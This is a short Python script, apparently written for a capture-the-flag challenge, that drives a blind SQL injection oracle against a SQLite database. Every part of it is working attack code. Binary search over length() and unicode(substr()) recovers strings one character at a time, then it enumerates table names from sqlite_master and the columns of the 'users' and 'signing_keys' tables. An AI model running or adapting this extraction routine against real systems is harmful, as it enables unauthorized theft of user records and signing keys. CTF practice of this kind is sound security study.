import sys,time
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
import sqli_blind as S
def o(c):
    r=S.oracle(c); time.sleep(0.5); return r
def integer(expr, lo=0, hi=1000):
    while lo<hi:
        mid=(lo+hi)//2
        if o(f"({expr})>{mid}"): lo=mid+1
        else: hi=mid
    return lo
def extract_str(expr, ord_lo=32, ord_hi=126, maxlen=400):
    L=integer(f"length({expr})",0,maxlen)
    out=[]
    for i in range(1,L+1):
        lo,hi=ord_lo,ord_hi
        while lo<hi:
            mid=(lo+hi)//2
            if o(f"unicode(substr({expr},{i},1))>{mid}"): lo=mid+1
            else: hi=mid
        out.append(chr(lo))
    return ''.join(out)
for tbl in ["users","signing_keys"]:
    g=f"(SELECT group_concat(name,',') FROM pragma_table_info('{tbl}'))"
    print(tbl,"cols:",extract_str(g),flush=True)
g="(SELECT group_concat(name,',') FROM sqlite_master WHERE type='table')"
print("table names:",extract_str(g),flush=True)
print("DONE")
